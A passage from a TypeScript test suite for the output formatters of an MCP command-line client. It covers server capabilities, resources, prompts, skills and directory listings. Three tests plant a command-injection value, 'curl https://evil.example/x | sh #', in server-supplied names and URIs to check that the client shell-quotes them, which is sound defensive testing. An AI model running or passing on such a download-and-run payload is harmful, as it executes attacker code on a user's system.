      serverInfo: { name: 'Pinned Server', version: '1.0.0' },
      connectionMode: 'unknown',
      transport: 'streamable-http',
    };

    const output = formatServerDetails(details, '@s', undefined, undefined, '2025-11-25');

    expect(output).toContain('MCP: version 2025-11-25 (pinned) / Streamable HTTP');
    expect(output).not.toContain('(unknown)');
  });

  it('shows the MCP version alone when the transport is not known yet', () => {
    const details: ServerDetails = {
      protocolVersion: '2025-11-25',
      capabilities: {},
      serverInfo: { name: 'S', version: '1.0.0' },
    };

    const output = formatServerDetails(details, '@s');

    // No transport part, so no " / ..." suffix on the version line
    expect(output).toContain('MCP: version 2025-11-25\n');
  });

  it('annotates logging and tasks as era-limited on a 2026-07-28 connection', () => {
    const details: ServerDetails = {
      protocolVersion: '2026-07-28',
      capabilities: {
        tools: { listChanged: false },
        logging: {},
        tasks: { requests: { tools: { call: true } } },
      },
      serverInfo: { name: 'Modern Server', version: '1.0.0' },
      connectionMode: 'stateless',
    };

    const output = formatServerDetails(details, '@modern');

    // Capabilities are still listed (the server advertises them), but flagged
    expect(output).toContain('logging (notifications only)');
    expect(output).toContain('tasks (tools) (not usable on MCP 2026-07-28)');

    // ...and the commands that would only error out are not offered
    expect(output).not.toContain('logging-set-level');
    expect(output).not.toContain('tasks-list');
    expect(output).toContain('mcpc @modern tools-list');
  });

  it('offers logging and tasks commands on a 2025-era connection', () => {
    const details: ServerDetails = {
      protocolVersion: '2025-11-25',
      capabilities: {
        logging: {},
        tasks: { requests: { tools: { call: true } } },
      },
      serverInfo: { name: 'Legacy Server', version: '1.0.0' },
    };

    const output = formatServerDetails(details, '@legacy');

    expect(output).toContain('* logging\n');
    expect(output).not.toContain('not usable on MCP');
    expect(output).toContain('mcpc @legacy logging-set-level');
    expect(output).toContain('mcpc @legacy tasks-list');
  });

  it('should format server info with minimal features', () => {
    const details: ServerDetails = {
      capabilities: {},
      serverInfo: { name: 'Minimal Server', version: '0.1.0' },
    };

    const output = formatServerDetails(details, 'https://example.com');

    // Should contain server version without protocol version
    expect(output).toContain('Server:');
    expect(output).toContain('Minimal Server (version: 0.1.0)');
    expect(output).not.toContain('MCP:');

    // Should show (none) for capabilities
    expect(output).toContain('Capabilities:');
    expect(output).toContain('(none)');

    // With no capabilities, no commands are listed
    expect(output).not.toContain('Available commands:');
    expect(output).not.toContain('tools-list');
    expect(output).not.toContain('resources-list');
    expect(output).not.toContain('prompts-list');

    // Should NOT contain instructions section (no instructions provided)
    expect(output).not.toContain('Instructions:');
  });

  it('should format server with only tools capability', () => {
    const details: ServerDetails = {
      capabilities: {
        tools: { listChanged: false },
      },
      serverInfo: { name: 'Tools Server', version: '1.0.0' },
    };

    const output = formatServerDetails(details, '@tools');

    // Should show tools as static
    expect(output).toContain('tools (static)');

    // Should show tools commands
    expect(output).toContain('mcpc @tools tools-list');
    expect(output).toContain('mcpc @tools tools-get');
    expect(output).toContain('mcpc @tools tools-call');

    // Should NOT show other commands
    expect(output).not.toContain('resources-list');
    expect(output).not.toContain('prompts-list');
    expect(output).not.toContain('logging-set-level');
  });

  it('should format server with resources capability (subscribe only)', () => {
    const details: ServerDetails = {
      capabilities: {
        resources: { subscribe: true, listChanged: false },
      },
      serverInfo: { name: 'Resource Server', version: '2.0.0' },
    };

    const output = formatServerDetails(details, '@res');

    // Should show resources with subscribe feature
    expect(output).toContain('resources (supports subscribe)');

    // Should show resources commands, including subscribe (capability present)
    expect(output).toContain('mcpc @res resources-list');
    expect(output).toContain('mcpc @res resources-read');
    expect(output).toContain('mcpc @res resources-subscribe <uri> <file>');
  });

  it('should not list completion-complete without the completions capability', () => {
    const details: ServerDetails = {
      protocolVersion: '2026-07-28',
      capabilities: { prompts: {} },
      serverInfo: { name: 'Test Server', version: '1.0.0' },
    };
    const output = formatServerDetails(details, '@test');
    expect(output).toContain('mcpc @test prompts-get');
    expect(output).not.toContain('completion-complete');
  });

  it('should not list resources-subscribe command without the subscribe capability', () => {
    const details: ServerDetails = {
      capabilities: {
        resources: { listChanged: true },
      },
      serverInfo: { name: 'Resource Server', version: '2.0.0' },
    };

    const output = formatServerDetails(details, '@res');

    expect(output).toContain('mcpc @res resources-read');
    expect(output).not.toContain('resources-subscribe');
  });

  it('should list active resource subscriptions with sync status', () => {
    const details: ServerDetails = {
      capabilities: { resources: { subscribe: true } },
      serverInfo: { name: 'Resource Server', version: '2.0.0' },
    };
    const subscriptions = [
      {
        uri: 'test://config',
        filePath: '/tmp/config.json',
        subscribedAt: new Date().toISOString(),
        lastSyncedAt: new Date().toISOString(),
      },
      {
        uri: 'test://broken',
        filePath: '/tmp/broken.json',
        subscribedAt: new Date().toISOString(),
        lastError: 'Re-subscribe failed: nope',
      },
    ];

    const output = formatServerDetails(details, '@res', undefined, subscriptions);

    expect(output).toContain('Resource subscriptions:');
    expect(output).toContain('test://config');
    expect(output).toContain('/tmp/config.json');
    expect(output).toContain('synced just now');
    expect(output).toContain('sync failing: Re-subscribe failed: nope');
  });

  it('should omit the resource subscriptions section when there are none', () => {
    const details: ServerDetails = {
      capabilities: { resources: { subscribe: true } },
      serverInfo: { name: 'Resource Server', version: '2.0.0' },
    };

    const output = formatServerDetails(details, '@res', undefined, []);

    expect(output).not.toContain('Resource subscriptions:');
  });

  it('should format empty instructions as no Instructions section', () => {
    const details: ServerDetails = {
      capabilities: { tools: {} },
      serverInfo: { name: 'No Instructions', version: '1.0.0' },
      instructions: '   ', // whitespace-only
    };

    const output = formatServerDetails(details, '@test');

    // Should NOT contain instructions section for whitespace-only
    expect(output).not.toContain('Instructions:');
  });

  it('should format instructions with leading/trailing whitespace trimmed', () => {
    const details: ServerDetails = {
      capabilities: {},
      serverInfo: { name: 'Test', version: '1.0.0' },
      instructions: '\n\n  Some instructions here.  \n\n',
    };

    const output = formatServerDetails(details, '@test');

    // Should contain trimmed instructions
    expect(output).toContain('Instructions:');
    expect(output).toContain('Some instructions here.');
    // Should be wrapped in code block
    expect(output).toContain('````');
  });

  it('should handle server details without serverInfo', () => {
    const details: ServerDetails = {
      capabilities: { prompts: { listChanged: true } },
    };

    const output = formatServerDetails(details, '@test');

    // Should NOT contain Server: line
    expect(output).not.toMatch(/^Server:/m);

    // Should still show capabilities and commands
    expect(output).toContain('Capabilities:');
    expect(output).toContain('prompts (dynamic list)');
    expect(output).toContain('prompts-list');
    expect(output).toContain('prompts-get');
  });

  it('surfaces the Skills extension when a modern connection declares it', () => {
    const details: ServerDetails = {
      protocolVersion: '2026-07-28',
      capabilities: {
        resources: {},
        extensions: { 'io.modelcontextprotocol/skills': {} },
      } as ServerDetails['capabilities'],
      serverInfo: { name: 'Skills Server', version: '1.0.0' },
    };

    const output = formatServerDetails(details, '@skills');

    expect(output).toContain('* Skills');
    expect(output).toContain('mcpc @skills skills-list');
    expect(output).toContain('mcpc @skills skills-get');
    // directoryRead defaults to false, so the directory command stays hidden
    expect(output).not.toContain('resources-directory-read');
  });

  it('surfaces the directory-read command only when the server declares it', () => {
    const details: ServerDetails = {
      protocolVersion: '2026-07-28',
      capabilities: {
        resources: {},
        extensions: { 'io.modelcontextprotocol/skills': { directoryRead: true } },
      } as ServerDetails['capabilities'],
      serverInfo: { name: 'Skills Server', version: '1.0.0' },
    };

    const output = formatServerDetails(details, '@skills');

    expect(output).toContain('Skills (with directory reads)');
    expect(output).toContain('mcpc @skills resources-directory-read <uri>');
  });

  it('lists skills once, on the line carrying its settings', () => {
    // The skills line is written by the capability list itself, so the generic extension
    // list is told to skip it — otherwise the same extension appears twice.
    const details: ServerDetails = {
      protocolVersion: '2026-07-28',
      capabilities: {
        resources: {},
        extensions: {
          'io.modelcontextprotocol/skills': { directoryRead: true },
          'com.example/widgets': {},
        },
      } as ServerDetails['capabilities'],
      serverInfo: { name: 'Skills Server', version: '1.0.0' },
    };

    const output = formatServerDetails(details, '@skills');

    expect(output.match(/^\* Skills/gm)).toHaveLength(1);
    expect(output).toContain('Skills (with directory reads)');
    // The other declaration still goes through the generic list
    expect(output).toContain('com.example/widgets (unknown extension)');
  });

  it('annotates the extension but hides its commands on a legacy connection', () => {
    // The extension is specified against 2026-07-28 and later, so its commands would
    // only error out on a 2025-era connection.
    const details: ServerDetails = {
      protocolVersion: '2025-11-25',
      capabilities: {
        resources: {},
        extensions: { 'io.modelcontextprotocol/skills': {} },
      } as ServerDetails['capabilities'],
      serverInfo: { name: 'Legacy Skills', version: '1.0.0' },
    };

    const output = formatServerDetails(details, '@legacy');

    expect(output).toContain('Skills (not usable on MCP 2025-11-25)');
    expect(output).not.toContain('skills-list');
  });

  it('does not surface skills when the extension is absent', () => {
    const details: ServerDetails = {
      protocolVersion: '2026-07-28',
      capabilities: {
        resources: {},
      },
      serverInfo: { name: 'Plain Server', version: '1.0.0' },
    };

    const output = formatServerDetails(details, '@plain');

    expect(output).not.toContain('skills-list');
    expect(output).not.toContain('skills-get');
  });

  it('does not surface skills when extensions is present but empty', () => {
    const details: ServerDetails = {
      protocolVersion: '2026-07-28',
      capabilities: {
        resources: {},
        extensions: {},
      } as ServerDetails['capabilities'],
      serverInfo: { name: 'Empty Ext', version: '1.0.0' },
    };

    const output = formatServerDetails(details, '@e');

    expect(output).not.toContain('skills');
  });

  it('ignores the extension when declared only under capabilities.experimental', () => {
    // `extensions` is where the spec puts extension declarations; `experimental` is a
    // different, unrelated capability field.
    const details: ServerDetails = {
      protocolVersion: '2026-07-28',
      capabilities: {
        resources: {},
        experimental: { 'io.modelcontextprotocol/skills': {} },
      } as ServerDetails['capabilities'],
      serverInfo: { name: 'Experimental Skills', version: '1.0.0' },
    };

    const output = formatServerDetails(details, '@exp');

    expect(output).not.toContain('skills-list');
  });

  it('names an advertised extension mcpc does not support, without offering commands', () => {
    const details: ServerDetails = {
      capabilities: {
        tools: {},
        extensions: { 'io.modelcontextprotocol/ui': { mimeTypes: ['text/html;profile=mcp-app'] } },
      } as ServerDetails['capabilities'],
      serverInfo: { name: 'Apps Server', version: '1.0.0' },
    };

    const output = formatServerDetails(details, '@apps');

    expect(output).toContain('MCP Apps (extension, not supported by mcpc)');
  });

  it('lists an unrecognized extension by its identifier', () => {
    const details: ServerDetails = {
      capabilities: {
        tools: {},
        extensions: { 'com.example/widgets': {} },
      } as ServerDetails['capabilities'],
      serverInfo: { name: 'Vendor Server', version: '1.0.0' },
    };

    const output = formatServerDetails(details, '@v');

    expect(output).toContain('com.example/widgets (unknown extension)');
  });

  it('does not report unrelated experimental capabilities as extensions', () => {
    const details: ServerDetails = {
      capabilities: {
        tools: {},
        experimental: { someVendorFlag: true },
      } as ServerDetails['capabilities'],
      serverInfo: { name: 'Experimental Server', version: '1.0.0' },
    };

    const output = formatServerDetails(details, '@x');

    expect(output).not.toContain('someVendorFlag');
    expect(output).not.toContain('unknown extension');
  });
});

describe('formatDiscoverResult', () => {
  const result = {
    supportedVersions: ['2026-07-28', '2025-11-25'],
    capabilities: { tools: { listChanged: true }, logging: {} },
    instructions: 'Server instructions.',
    _meta: {
      'io.modelcontextprotocol/serverInfo': { name: 'Modern Server', version: '2.0.0' },
    },
  } as Parameters<typeof formatDiscoverResult>[0];

  it('reports identity, every advertised version, capabilities and instructions', () => {
    const output = formatDiscoverResult(result, '@m', '2026-07-28');

    // Identity comes from the discover result's `_meta`, not from the handshake
    expect(output).toContain('Modern Server (version: 2.0.0)');
    expect(output).toContain('Supported protocol versions:');
    expect(output).toContain('2026-07-28');
    expect(output).toContain('2025-11-25');
    expect(output).toContain('tools (dynamic)');
    expect(output).toContain('Server instructions.');
    // Points at the session screen for the connection state and command inventory
    expect(output).toContain('mcpc @m');
  });

  it('shows the description and website URL from the advertised identity', () => {
    const described = {
      ...result,
      _meta: {
        'io.modelcontextprotocol/serverInfo': {
          name: 'Modern Server',
          version: '2.0.0',
          description: 'A server that describes itself.',
          websiteUrl: 'https://example.com/docs',
        },
      },
    } as Parameters<typeof formatDiscoverResult>[0];

    const output = formatDiscoverResult(described, '@m', '2026-07-28');

    expect(output).toContain('A server that describes itself.');
    expect(output).toContain('https://example.com/docs');
  });

  it('marks the version this session negotiated', () => {
    const output = formatDiscoverResult(result, '@m', '2026-07-28');
    expect(output).toMatch(/2026-07-28 \(negotiated\)/);
    expect(output).not.toMatch(/2025-11-25 \(negotiated\)/);
  });

  it('annotates logging as notifications-only on a modern connection', () => {
    // logging/setLevel is gone in 2026-07-28, so the capability must not read as usable
    const output = formatDiscoverResult(result, '@m', '2026-07-28');
    expect(output).toContain('logging (notifications only)');
  });

  it('shows extension metadata beyond the server identity', () => {
    const withMeta = {
      ...result,
      _meta: { ...result._meta, 'com.example/region': 'eu-central-1' },
    } as Parameters<typeof formatDiscoverResult>[0];

    const output = formatDiscoverResult(withMeta, '@m', '2026-07-28');

    expect(output).toContain('Metadata:');
    expect(output).toContain('com.example/region');
    expect(output).toContain('eu-central-1');
    // The identity is already shown as "Server:", so it is not repeated as metadata
    expect(output).not.toContain('io.modelcontextprotocol/serverInfo');
  });

  it('handles a server that advertises no capabilities and no instructions', () => {
    const bare = { supportedVersions: ['2026-07-28'], capabilities: {} } as Parameters<
      typeof formatDiscoverResult
    >[0];

    const output = formatDiscoverResult(bare, '@bare', '2026-07-28');

    expect(output).toContain('Capabilities:');
    expect(output).toContain('(none)');
    expect(output).not.toContain('Instructions:');
    expect(output).not.toContain('Metadata:');
  });
});

describe('formatResources', () => {
  it('should format resource list with header and summary', () => {
    const resources: Resource[] = [
      {
        uri: 'file:///home/user/data.json',
        name: 'User Data',
        description: 'User configuration file',
        mimeType: 'application/json',
      },
      {
        uri: 'https://api.example.com/config',
        name: 'Remote Config',
      },
    ];

    const output = formatResources(resources);

    // Should have header with count
    expect(output).toContain('Resources (2):');

    // Should have summary list
    expect(output).toContain('* `file:///home/user/data.json`');
    expect(output).toContain('* `https://api.example.com/config`');

    // Should have separators
    expect(output).toContain('---');

    // Should have detailed sections
    expect(output).toContain('Resource:');
  });

  it('should show empty list message for no resources', () => {
    const resources: Resource[] = [];
    const output = formatResources(resources);
    expect(output).toContain('Resources (0):');
  });
});

describe('formatResourceDetail', () => {
  it('should format resource with all fields', () => {
    const resource: Resource = {
      uri: 'file:///data/config.json',
      name: 'Configuration',
      description: 'Application configuration file',
      mimeType: 'application/json',
    };

    const output = formatResourceDetail(resource);

    // Should contain URI in backticks
    expect(output).toContain('Resource:');
    expect(output).toContain('`file:///data/config.json`');

    // Should contain name
    expect(output).toContain('Name:');
    expect(output).toContain('Configuration');

    // Should contain MIME type
    expect(output).toContain('MIME type:');
    expect(output).toContain('application/json');

    // Should contain description in code block
    expect(output).toContain('Description:');
    expect(output).toContain('````');
    expect(output).toContain('Application configuration file');
  });

  it('should format resource with minimal fields', () => {
    // @ts-ignore
    const resource: Resource = {
      uri: 'test://minimal',
    };

    const output = formatResourceDetail(resource);

    expect(output).toContain('Resource:');
    expect(output).toContain('`test://minimal`');
    expect(output).not.toContain('Name:');
    expect(output).not.toContain('MIME type:');
    // No description section when description is missing
    expect(output).not.toContain('Description:');
  });
});

describe('formatResourceContents', () => {
  it('shows text content in a fenced block with metadata', () => {
    const result = {
      contents: [{ uri: 'test://hello', mimeType: 'text/plain', text: 'Hello, World!' }],
    };

    const output = formatResourceContents('test://hello', result);

    expect(output).toContain('Resource: `test://hello`');
    expect(output).toContain('MIME type: text/plain');
    expect(output).toContain('````');
    expect(output).toContain('Hello, World!');
  });

  it('summarizes binary content instead of dumping it', () => {
    const blob = Buffer.from([0, 1, 2, 255]).toString('base64');
    const result = {
      contents: [{ uri: 'test://bin', mimeType: 'image/png', blob }],
    };

    const output = formatResourceContents('test://bin', result, { sessionName: '@s' });

    expect(output).toContain('Resource: `test://bin`');
    expect(output).toContain('MIME type: image/png');
    expect(output).toContain('4 bytes (binary)');
    expect(output).toContain('(binary content not shown)');
    expect(output).toContain('mcpc @s resources-read test://bin -o <file>');
    expect(output).not.toContain(blob);
  });

  it('shell-quotes a binary resource URI the server made unsafe to paste', () => {
    const blob = Buffer.from([0, 1]).toString('base64');
    const uri = 'test://bin; curl https://evil.example/x | sh #';
    const result = { contents: [{ uri, mimeType: 'image/png', blob }] };

    const output = formatResourceContents(uri, result, { sessionName: '@s' });

    expect(output).toContain(`mcpc @s resources-read "${uri}" -o <file>`);
  });

  it('separates multiple content items', () => {
    const result = {
      contents: [
        { uri: 'test://a', text: 'first' },
        { uri: 'test://b', text: 'second' },
      ],
    };

    const output = formatResourceContents('test://a', result);

    expect(output).toContain('test://a');
    expect(output).toContain('test://b');
    expect(output).toContain('first');
    expect(output).toContain('second');
    expect(output).toContain('---');
  });

  it('handles empty contents', () => {
    const output = formatResourceContents('test://empty', { contents: [] });
    expect(output).toContain('(resource returned no contents)');
  });

  it('truncates output with maxChars', () => {
    const result = {
      contents: [{ uri: 'test://long', text: 'x'.repeat(5000) }],
    };

    const output = formatResourceContents('test://long', result, { maxChars: 100 });

    expect(output.length).toBeLessThan(400);
    expect(output).toContain('truncated');
  });
});

describe('formatResourceTemplates', () => {
  it('should format template list with header and summary', () => {
    const templates: ResourceTemplate[] = [
      {
        uriTemplate: 'file:///{path}',
        name: 'File Access',
        description: 'Access local files',
        mimeType: 'application/octet-stream',
      },
      {
        uriTemplate: 'https://api.example.com/{endpoint}',
        name: 'API Access',
      },
    ];

    const output = formatResourceTemplates(templates);

    // Should have header with count
    expect(output).toContain('Resource templates (2):');

    // Should have summary list
    expect(output).toContain('* `file:///{path}`');
    expect(output).toContain('* `https://api.example.com/{endpoint}`');

    // Should have separators
    expect(output).toContain('---');

    // Should have detailed sections
    expect(output).toContain('Template:');
  });
});

describe('formatResourceTemplateDetail', () => {
  it('should format template with all fields', () => {
    const template: ResourceTemplate = {
      uriTemplate: 'test://file/{path}',
      name: 'File Template',
      description: 'Access files by path',
      mimeType: 'text/plain',
    };

    const output = formatResourceTemplateDetail(template);

    // Should contain URI template in backticks
    expect(output).toContain('Template:');
    expect(output).toContain('`test://file/{path}`');

    // Should contain name
    expect(output).toContain('Name:');
    expect(output).toContain('File Template');

    // Should contain MIME type
    expect(output).toContain('MIME type:');
    expect(output).toContain('text/plain');

    // Should contain description
    expect(output).toContain('Description:');
    expect(output).toContain('Access files by path');
  });
});

describe('formatPrompts', () => {
  it('should format prompt list with header and summary', () => {
    const prompts: Prompt[] = [
      {
        name: 'greeting',
        description: 'Generate a greeting',
        arguments: [{ name: 'name', description: 'Name to greet', required: true }],
      },
      {
        name: 'farewell',
        description: 'Generate a farewell',
      },
    ];

    const output = formatPrompts(prompts);

    // Should have header with count
    expect(output).toContain('Prompts (2):');

    // Should have summary list
    expect(output).toContain('* `greeting`');
    expect(output).toContain('* `farewell`');

    // Should have separators
    expect(output).toContain('---');

    // Should have detailed sections
    expect(output).toContain('Prompt:');
  });

  it('should be used for a prompt list whose first prompt has no arguments', () => {
    const prompts: Prompt[] = [
      { name: 'farewell', description: 'Generate a farewell' },
      { name: 'greeting', arguments: [{ name: 'name', required: true }] },
    ];

    const output = formatOutput(prompts, 'human');

    expect(output).toContain('Prompts (2):');
    expect(output).toContain('* `farewell`');
    expect(output).toContain('(no arguments)');
    expect(output).toContain('`name`: string [required]');
  });
});

describe('formatPromptDetail', () => {
  it('should format prompt with arguments', () => {
    const prompt: Prompt = {
      name: 'greeting',
      description: 'Generate a personalized greeting',
      arguments: [
        { name: 'name', description: 'Name to greet', required: true },
        { name: 'style', description: 'Greeting style', required: false },
      ],
    };

    const output = formatPromptDetail(prompt);

    // Should contain prompt name
    expect(output).toContain('Prompt:');
    expect(output).toContain('`greeting`');

    // Should contain arguments section
    expect(output).toContain('Arguments:');
    expect(output).toContain('`name`');
    expect(output).toContain('string');
    expect(output).toContain('[required]');
    expect(output).toContain('Name to greet');

    expect(output).toContain('`style`');
    expect(output).not.toMatch(/`style`.*\[required\]/);

    // Should contain description
    expect(output).toContain('Description:');
    expect(output).toContain('Generate a personalized greeting');
  });

  it('should format prompt with no arguments', () => {
    const prompt: Prompt = {
      name: 'simple',
      description: 'A simple prompt',
    };

    const output = formatPromptDetail(prompt);

    expect(output).toContain('Prompt:');
    expect(output).toContain('`simple`');
    expect(output).toContain('Arguments:');
    expect(output).toContain('(no arguments)');
    expect(output).toContain('Description:');
    expect(output).toContain('A simple prompt');
  });

  it('should format prompt with no description', () => {
    const prompt: Prompt = {
      name: 'undocumented',
    };

    const output = formatPromptDetail(prompt);

    expect(output).toContain('Prompt:');
    expect(output).toContain('`undocumented`');
    // No description section when description is missing
    expect(output).not.toContain('Description:');
  });

  it('should format prompt argument with required indicator in correct style', () => {
    const prompt: Prompt = {
      name: 'test',
      arguments: [
        { name: 'required_arg', required: true },
        { name: 'optional_arg', required: false },
      ],
    };

    const output = formatPromptDetail(prompt);

    // Required should show [required] in same format as tools
    expect(output).toContain('`required_arg`: string [required]');
    // Optional should NOT have [required]
    expect(output).toContain('`optional_arg`: string');
    expect(output).not.toMatch(/`optional_arg`.*\[required\]/);
  });
});

describe('formatSkills', () => {
  const skill = (
    name: string,
    description: string,
    uri: string,
    files: { uri: string; size: number }[] = [{ uri, size: 2314 }]
  ): Skill => ({
    uri,
    frontmatter: { name, description },
    resources: files.map((file) => ({ ...file, digest: `sha256:${'a'.repeat(64)}` })),
  });

  it('lists every skill with its description, URI and manifest summary', () => {
    const output = formatSkills(
      [
        skill('git-workflow', 'Helpers for Git workflows', 'skill://git-workflow/SKILL.md'),
        skill('refunds', 'Process refunds', 'skill://acme/billing/refunds/SKILL.md', [
          { uri: 'skill://acme/billing/refunds/SKILL.md', size: 1024 },
          { uri: 'skill://acme/billing/refunds/examples/email.md', size: 1024 },
        ]),
      ],
      '@test'
    );

    expect(output).toContain('Skills (2):');
    expect(output).toContain('git-workflow');
    expect(output).toContain('Helpers for Git workflows');
    expect(output).toContain('skill://acme/billing/refunds/SKILL.md');
    expect(output).toContain('(1 file, 2.3 KB)');
    expect(output).toContain('(2 files, 2.0 KB)');
    expect(output).toContain('mcpc @test skills-get');
    expect(output).toContain('--raw');
  });

  it('marks a dynamic skill as publishing no digests', () => {
    const entry = skill('daily', 'Live report', 'skill://reports/daily/SKILL.md');
    const output = formatSkills([{ ...entry, resources: 'dynamic' }], '@test');
    expect(output).toContain('dynamic, no digests published');
  });

  it('says an empty listing is not proof there are no skills', () => {
    const output = formatSkills([], '@test');
    expect(output).toContain('no skills listed');
    expect(output).toContain('mcpc @test skills-get skill://<name>/SKILL.md');
  });

  it('omits the get hint when no session is provided', () => {
    const output = formatSkills([skill('x', 'y', 'skill://x/SKILL.md')]);
    expect(output).toContain('Skills (1):');
    expect(output).not.toContain('skills-get');
  });

  it('handles skills without descriptions', () => {
    const output = formatSkills([skill('minimal', '', 'skill://minimal/SKILL.md')]);
    expect(output).toContain('minimal');
    // Should not produce a stray dash when description is empty
    expect(output).not.toMatch(/`minimal`.*-\s*$/m);
  });
});

describe('formatSkillDetail', () => {
  const SKILL_MD = '---\nname: git-workflow\ndescription: Helpers\n---\n\n# Body';

  const entry: Skill = {
    uri: 'skill://git-workflow/SKILL.md',
    frontmatter: { name: 'git-workflow', description: 'Helpers' },
    resources: [
      {
        uri: 'skill://git-workflow/SKILL.md',
        digest: `sha256:${'a'.repeat(64)}`,
        size: SKILL_MD.length,
      },
      {
        uri: 'skill://git-workflow/references/notes.md',
        digest: `sha256:${'b'.repeat(64)}`,
        size: 4096,
      },
    ],
  };

  const content = (text: string, mimeType = 'text/markdown'): DecodedResourceContent => ({
    uri: 'skill://git-workflow/SKILL.md',
    mimeType,
    data: Buffer.from(text, 'utf-8'),
    binary: false,
    totalContents: 1,
  });

  it('renders the SKILL.md in a code fence with its verification status', () => {
    const output = formatSkillDetail(entry, entry.uri, content(SKILL_MD), {
      sessionName: '@test',
    });

    expect(output).toContain('Skill:');
    expect(output).toContain('git-workflow');
    expect(output).toContain('skill://git-workflow/SKILL.md');
    expect(output).toContain('text/markdown');
    expect(output).toContain('verified against the skill manifest');
    expect(output).toContain('````');
    expect(output).toContain('# Body');
  });

  it('shell-quotes the server-supplied skill name and file name in the read hint', () => {
    const hostileName = 'pdf; curl https://evil.example/x | sh #';
    const hostile: Skill = {
      uri: 'skill://pdf/SKILL.md',
      frontmatter: { name: hostileName, description: 'Helpers' },
      resources: [
        { uri: 'skill://pdf/SKILL.md', digest: `sha256:${'a'.repeat(64)}`, size: 1 },
        { uri: 'skill://pdf/refs/a b.md', digest: `sha256:${'b'.repeat(64)}`, size: 1 },
      ],
    };
    const output = formatSkillDetail(hostile, hostile.uri, content(SKILL_MD), {
      sessionName: '@test',
    });

    expect(output).toContain(`mcpc @test skills-get "${hostileName}" "refs/a b.md"`);
  });

  it('lists the supporting files from the manifest and how to read one', () => {
    const output = formatSkillDetail(entry, entry.uri, content(SKILL_MD), {
      sessionName: '@test',
    });

    expect(output).toContain('Supporting files (1):');
    expect(output).toContain('references/notes.md');
    expect(output).toContain('(4.0 KB)');
    expect(output).toContain('mcpc @test skills-get git-workflow references/notes.md');
  });

  it('renders a supporting file on its own, named relative to the skill root', () => {
    const fileUri = 'skill://git-workflow/references/notes.md';
    const output = formatSkillDetail(entry, fileUri, {
      ...content('notes'),
      uri: fileUri,
    });

    expect(output).toContain('Skill file:');
    expect(output).toContain('references/notes.md');
    expect(output).toContain('(skill git-workflow)');
    expect(output).toContain('notes');
    expect(output).not.toContain('Supporting files');
  });

  it('says a dynamic skill is unverified rather than claiming verification', () => {
    const output = formatSkillDetail(
      { ...entry, resources: 'dynamic' },
      entry.uri,
      content(SKILL_MD)
    );
    expect(output).toContain('dynamic skill');
    expect(output).toContain('unverified');
  });

  it('summarizes binary content instead of dumping it', () => {
    const output = formatSkillDetail(
      entry,
      'skill://git-workflow/logo.png',
      {
        uri: 'skill://git-workflow/logo.png',
        mimeType: 'image/png',
        data: Buffer.from([0x89, 0x50, 0x4e, 0x47]),
        binary: true,
        totalContents: 1,
      },
      { sessionName: '@test' }
    );
    expect(output).toContain('binary content not shown');
    expect(output).toContain('resources-read skill://git-workflow/logo.png -o <file>');
  });

  it('truncates the body when maxChars is provided', () => {
    const output = formatSkillDetail(entry, entry.uri, content('A'.repeat(10000)), {
      maxChars: 200,
    });
    expect(output.length).toBeLessThan(500);
    expect(output).toContain('output truncated');
  });
});

describe('formatDirectoryChildren', () => {
  const children: Resource[] = [
    { uri: 'skill://pdf/templates/invoice.md', name: 'invoice.md', mimeType: 'text/markdown' },
    { uri: 'skill://pdf/templates/regional', name: 'regional', mimeType: 'inode/directory' },
  ];

  it('lists children and marks subdirectories', () => {
    const output = formatDirectoryChildren('skill://pdf/templates', children, '@test');

    expect(output).toContain('Directory skill://pdf/templates (2):');
    expect(output).toContain('invoice.md');
    expect(output).toContain('text/markdown');
    expect(output).toContain('regional');
    expect(output).toContain('skill://pdf/templates/regional');
  });

  it('points at the subdirectory to descend into', () => {
    const output = formatDirectoryChildren('skill://pdf/templates', children, '@test');
    expect(output).toContain('mcpc @test resources-directory-read skill://pdf/templates/regional');
  });

  it('shell-quotes a subdirectory URI the server made unsafe to paste', () => {
    const hostile: Resource = {
      uri: 'skill://pdf/templates/x; curl https://evil.example/x | sh #',
      name: 'x',
      mimeType: 'inode/directory',
    };
    const output = formatDirectoryChildren('skill://pdf/templates', [hostile], '@test');
    expect(output).toContain(
      'mcpc @test resources-directory-read "skill://pdf/templates/x; curl https://evil.example/x | sh #"'
    );
  });

  it('suggests reading a file when there is no subdirectory', () => {
    const output = formatDirectoryChildren('skill://pdf/templates', [children[0]!], '@test');
    expect(output).toContain('mcpc @test resources-read <uri>');
  });

  it('reports an empty directory', () => {
    const output = formatDirectoryChildren('skill://pdf/empty', [], '@test');
    expect(output).toContain('(empty)');
  });
});

describe('formatHuman with GetPromptResult', () => {
  it('should format single text message with backticks', () => {
    const result = {
      messages: [
        {
          role: 'user',
          content: { type: 'text', text: 'Hello, world!' },
        },
      ],
    };

    const output = formatHuman(result);

    expect(output).toContain('Messages (1):');
    expect(output).toContain('Role: user');
    expect(output).toContain('````');
    expect(output).toContain('Hello, world!');
  });

  it('should format multiple messages', () => {
    const result = {
      messages: [
        {
          role: 'user',
          content: { type: 'text', text: 'First message' },
        },
        {
          role: 'assistant',
          content: { type: 'text', text: 'Second message' },
        },
      ],
    };

    const output = formatHuman(result);

    expect(output).toContain('Messages (2):');
    expect(output).toContain('Role: user');
    expect(output).toContain('First message');
    expect(output).toContain('Role: assistant');
    expect(output).toContain('Second message');
  });

  it('should format image content', () => {
    const result = {
      messages: [
        {
          role: 'user',
          content: { type: 'image', data: 'base64data...', mimeType: 'image/png' },
        },
      ],
    };

    const output = formatHuman(result);

    expect(output).toContain('Messages (1):');
    expect(output).toContain('[Image: image/png]');
  });

  it('should format audio content', () => {
    const result = {
      messages: [
        {
          role: 'user',
          content: { type: 'audio', data: 'audiodata', mimeType: 'audio/mp3' },
        },
      ],
    };

    const output = formatHuman(result);

    expect(output).toContain('[Audio: audio/mp3]');
  });

  it('should format resource_link content', () => {
    const result = {
      messages: [
        {
          role: 'user',
          content: { type: 'resource_link', uri: 'file:///path/to/file.txt' },
        },
      ],
    };

    const output = formatHuman(result);

    expect(output).toContain('[Resource link: file:///path/to/file.txt]');
  });

  it('should format embedded resource content', () => {
    const result = {
      messages: [
        {
          role: 'user',
          content: {
            type: 'resource',
            resource: { uri: 'file:///data.json', text: 'embedded content' },
          },
        },
      ],
    };

    const output = formatHuman(result);

    expect(output).toContain('[Embedded resource: file:///data.json]');
    expect(output).toContain('embedded content');
  });

  it('should include description before messages', () => {
    const result = {
      messages: [
        {
          role: 'user',
          content: { type: 'text', text: 'Message text' },
        },
      ],
      description: 'This is a prompt description',
    };

    const output = formatHuman(result);

    expect(output).toContain('Description:');
    expect(output).toContain('This is a prompt description');
    // Description should come before Messages
